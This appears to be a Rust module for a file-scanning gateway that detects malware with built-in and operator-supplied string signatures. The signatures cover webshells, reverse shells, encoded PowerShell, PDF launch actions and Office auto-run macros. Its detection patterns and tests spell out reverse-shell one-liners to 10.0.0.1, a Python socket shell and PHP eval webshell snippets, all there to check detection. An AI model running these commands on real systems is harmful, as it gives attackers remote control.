// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.
// SPDX-License-Identifier: MIT

//! Texts that only malware has.

use aho_corasick::{AhoCorasick, MatchKind};
use beerus::Result;
use data_encoding::HEXLOWER_PERMISSIVE;
use kinetio_http::json::{Value, from_slice};

use crate::domain::fail::invalid;
use crate::domain::policy::Severity;

/// The most signatures there may be, and the most texts in all.
const MOST: (usize, usize) = (10_000, 50_000);

/// One of the gateway's own: a file has it that has a text of every group.
/// In texts that begin with `(?i)` capitals do not count.
type Own = (&'static str, Severity, &'static [&'static [&'static str]]);

const OFFICE: &[&str] = &["word/", "xl/", "ppt/", "W\0o\0r\0d\0D\0o\0c", "W\0o\0r\0k\0b\0o\0o\0k", "VBA"];

/// They ask for what makes a text harmful, and not only for what it names: a
/// page about shells, a program that opens a socket and `rsync -e` are none
/// of these.
const OWN: [Own; 12] = [
    ("eicar_test_file", Severity::Critical, &[&["X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"]]),
    (
        "windows_pe_dropper",
        Severity::High,
        &[&["This program cannot be run in DOS mode", "This program must be run under Win32"]],
    ),
    (
        "php_webshell",
        Severity::Critical,
        &[
            &["<?", "(?i)<script language"],
            &[
                "(?i)eval($_POST",
                "(?i)eval($_GET",
                "(?i)eval($_REQUEST",
                "(?i)eval($_COOKIE",
                "(?i)eval(base64_decode(",
                "(?i)eval(gzinflate(",
                "(?i)assert($_",
                "(?i)base64_decode($_",
                "(?i)system($_",
                "(?i)shell_exec($_",
                "(?i)passthru($_",
                "(?i)popen($_",
                "(?i)preg_replace(\"/.*/e\"",
            ],
        ],
    ),
    (
        "jsp_aspx_webshell",
        Severity::Critical,
        &[
            &["<%", "<jsp:scriptlet", "(?i)<script runat"],
            &["Runtime.getRuntime().exec", "new ProcessBuilder", "System.Diagnostics.Process", "ProcessStartInfo"],
        ],
    ),
    (
        "reverse_shell",
        Severity::High,
        &[&[
            ">& /dev/tcp/",
            ">&/dev/tcp/",
            "<>/dev/tcp/",
            "<> /dev/tcp/",
            "bash -i >&",
            "sh -i >&",
            " nc -e /",
            "\nnc -e /",
            ";nc -e /",
            "|nc -e /",
            "/nc -e /",
            "`nc -e /",
            "\"nc -e /",
            "'nc -e /",
            "ncat -e /",
            "mkfifo /tmp/",
        ]],
    ),
    (
        "reverse_shell_python",
        Severity::High,
        &[&["socket.SOCK_STREAM", "socket.socket()"], &["os.dup2("], &["/bin/sh", "/bin/bash", "pty.spawn("]],
    ),
    (
        "powershell_encoded_command",
        Severity::High,
        &[&["(?i)powershell", "(?i)pwsh"], &["(?i) -enc ", "(?i) -encodedcommand ", "(?i) -ec ", "(?i) -encoded "]],
    ),
    ("pdf_javascript", Severity::Medium, &[&["%PDF-"], &["/JavaScript"]]),
    ("pdf_auto_launch", Severity::High, &[&["%PDF-"], &["/Launch"]]),
    ("office_macro_autoexec", Severity::Medium, &[OFFICE, &["Auto_Open", "AutoOpen", "Document_Open", "Workbook_Open"]]),
    ("embedded_html_script", Severity::Medium, &[&["(?i)<script", "(?i)javascript:", "(?i)onerror="]]),
    (
        "shortcut_command",
        Severity::High,
        &[&["L\0\0\0\x01\x14\x02\0"], &["(?i)p\0o\0w\0e\0r\0s\0h\0e\0l\0l", "(?i)c\0m\0d\0.\0e\0x\0e"]],
    ),
];

#[derive(Debug)]
struct Signature {
    name: String,
    severity: Severity,
    /// It needs one text of each.
    groups: Vec<Vec<usize>>,
}

/// All signatures, which a file is looked through for once.
#[derive(Debug)]
pub struct Signatures {
    all: Vec<Signature>,
    /// Each text, and whether capitals count in it.
    texts: Vec<(Vec<u8>, bool)>,
    finder: AhoCorasick,
}

fn bad(name: &str, why: &str) -> beerus::Error {
    invalid(format!("the signature {name:?} {why}"))
}

/// One text of a file's signature: its bytes, and whether capitals count.
fn text_of(name: &str, text: &Value) -> Result<(Vec<u8>, bool)> {
    let say = |key| text.get(key).and_then(Value::as_str).unwrap_or_default();
    let bytes = match (say("text"), say("hex")) {
        ("", "") => return Err(bad(name, "has an empty text")),
        (text, "") => text.as_bytes().to_vec(),
        ("", hex) => {
            let hex: String = hex.chars().filter(|c| !c.is_whitespace()).collect();
            HEXLOWER_PERMISSIVE.decode(hex.as_bytes()).map_err(|_| bad(name, "has a hex text that is none"))?
        }
        _ => return Err(bad(name, "has a text and a hex text in one")),
    };
    Ok((bytes, text.get("case_insensitive").and_then(Value::as_bool) != Some(true)))
}

impl Signatures {
    /// The gateway's own, and those in the text of an operator's file.
    ///
    /// # Errors
    /// What is wrong with that.
    pub fn read(more: Option<&[u8]>) -> Result<Self> {
        let (mut all, mut texts) = (Vec::new(), Vec::new());
        let mut add = |name: &str, severity, groups: Vec<Vec<(Vec<u8>, bool)>>| {
            let mut number = |text| {
                texts.push(text);
                texts.len() - 1
            };
            let groups = groups.into_iter().map(|group| group.into_iter().map(&mut number).collect()).collect();
            all.push(Signature { name: name.to_owned(), severity, groups });
        };
        for (name, severity, groups) in OWN {
            let text = |text: &&str| match text.strip_prefix("(?i)") {
                Some(rest) => (rest.as_bytes().to_vec(), false),
                None => (text.as_bytes().to_vec(), true),
            };
            add(name, severity, groups.iter().map(|group| group.iter().map(text).collect()).collect());
        }
        if let Some(more) = more {
            let list: Value = from_slice(more).map_err(|_| invalid("the signatures are no JSON"))?;
            for one in list.as_array().ok_or_else(|| invalid("the signatures are no list"))?.iter().take(MOST.0 + 1) {
                let (name, severity, groups) = Self::one(one)?;
                add(name, severity, groups);
            }
        }
        if all.len() > MOST.0 || texts.len() > MOST.1 {
            return Err(invalid(format!("there are more than {} signatures, or {} texts in them", MOST.0, MOST.1)));
        }
        let mut finder = AhoCorasick::builder();
        finder.ascii_case_insensitive(true).match_kind(MatchKind::Standard);
        let finder = finder.build(texts.iter().map(|(text, _)| text)).map_err(|e| invalid(format!("the signatures: {e}")))?;
        Ok(Self { all, texts, finder })
    }

    #[expect(clippy::type_complexity, reason = "it is taken apart at once")]
    fn one(from: &Value) -> Result<(&str, Severity, Vec<Vec<(Vec<u8>, bool)>>)> {
        let say = |key| from.get(key).and_then(Value::as_str).unwrap_or_default();
        let name = say("name");
        if name.is_empty() {
            return Err(invalid("one of the signatures has no name"));
        }
        let severity = match say("severity").to_ascii_lowercase().as_str() {
            "low" => Severity::Low,
            "medium" => Severity::Medium,
            "high" => Severity::High,
            "critical" => Severity::Critical,
            _ => return Err(bad(name, "has no severity: low, medium, high or critical")),
        };
        let strings = from.get("strings").and_then(Value::as_array).filter(|all| !all.is_empty());
        let strings = strings.ok_or_else(|| bad(name, "has no strings"))?;
        let texts: Vec<_> = strings.iter().map(|text| text_of(name, text)).collect::<Result<_>>()?;
        let groups = match say("mode") {
            "" | "any" => vec![texts],
            "all" => texts.into_iter().map(|text| vec![text]).collect(),
            _ => return Err(bad(name, "has a mode that is neither any nor all")),
        };
        Ok((name, severity, groups))
    }

    /// The names of those a file has that are at least so bad.
    pub fn of(&self, content: &[u8], least: Severity) -> Vec<&str> {
        let mut found = vec![false; self.texts.len()];
        for hit in self.finder.find_overlapping_iter(content) {
            let number = hit.pattern().as_usize();
            let Some((text, is_exact)) = self.texts.get(number) else { continue };
            if !is_exact || content.get(hit.start()..hit.end()) == Some(text) {
                found.get_mut(number).into_iter().for_each(|found| *found = true);
            }
        }
        let has = |number: &usize| found.get(*number) == Some(&true);
        let is_bad = |one: &&Signature| one.severity >= least && one.groups.iter().all(|group| group.iter().any(has));
        self.all.iter().filter(is_bad).map(|one| one.name.as_str()).collect()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn malware_is_told_from_what_looks_like_it() -> Result<()> {
        let own = Signatures::read(None)?;
        let of = |text: &str| own.of(text.as_bytes(), Severity::High);
        for (text, name) in [
            ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", "eicar_test_file"),
            ("<?php EVAL($_POST['x']);", "php_webshell"),
            ("<% Runtime.getRuntime().exec(cmd); %>", "jsp_aspx_webshell"),
            ("bash -i >& /dev/tcp/10.0.0.1/80 0>&1", "reverse_shell"),
            ("import os;nc -e /bin/sh 10.0.0.1 1", "reverse_shell"),
            (
                "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);os.dup2(s.fileno(),0);call(['/bin/sh'])",
                "reverse_shell_python",
            ),
            ("PowerShell -NoP -Enc SQBFAFgA", "powershell_encoded_command"),
            ("%PDF-1.4 /S /Launch", "pdf_auto_launch"),
        ] {
            assert_eq!(of(text), [name], "{text}");
        }
        for text in [
            "rsync -e ssh a b",
            "sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)",
            "powershell: Out-File -Encoding utf8",
            "eval($_POST['x']) is dangerous",
            "var p = new System.Diagnostics.Process();",
            "%PDF-1.4 /JavaScript",
        ] {
            assert!(of(text).is_empty(), "{text}: {:?}", of(text));
        }
        assert_eq!(own.of(b"%PDF-1.4 /JavaScript", Severity::Medium), ["pdf_javascript"]);
        Ok(())
    }

    #[test]
    fn an_operator_has_some_too() -> Result<()> {
        let more = br#"[{"name":"a","severity":"High","strings":[{"text":"Abc"},{"hex":"00 FF"}],"mode":"all"},
            {"name":"b","severity":"critical","strings":[{"text":"xyz","case_insensitive":true},{"text":"Q9"}]}]"#;
        let all = Signatures::read(Some(more))?;
        assert_eq!(all.of(b"..Abc..\x00\xff", Severity::High), ["a"]);
        assert_eq!(all.of(b"..abc..\x00\xff..XyZ", Severity::High), ["b"]);
        assert!(all.of(b"Abc q9", Severity::High).is_empty());
        for bad in [
            "{}",
            "[{}]",
            r#"[{"name":"a","severity":"bad","strings":[{"text":"a"}]}]"#,
            r#"[{"name":"a","severity":"low","strings":[]}]"#,
            r#"[{"name":"a","severity":"low","strings":[{"text":""}]}]"#,
            r#"[{"name":"a","severity":"low","strings":[{"hex":"0"}]}]"#,
            r#"[{"name":"a","severity":"low","strings":[{"text":"a"}],"mode":"one"}]"#,
        ] {
            assert!(Signatures::read(Some(bad.as_bytes())).is_err(), "{bad}");
        }
        Ok(())
    }
}
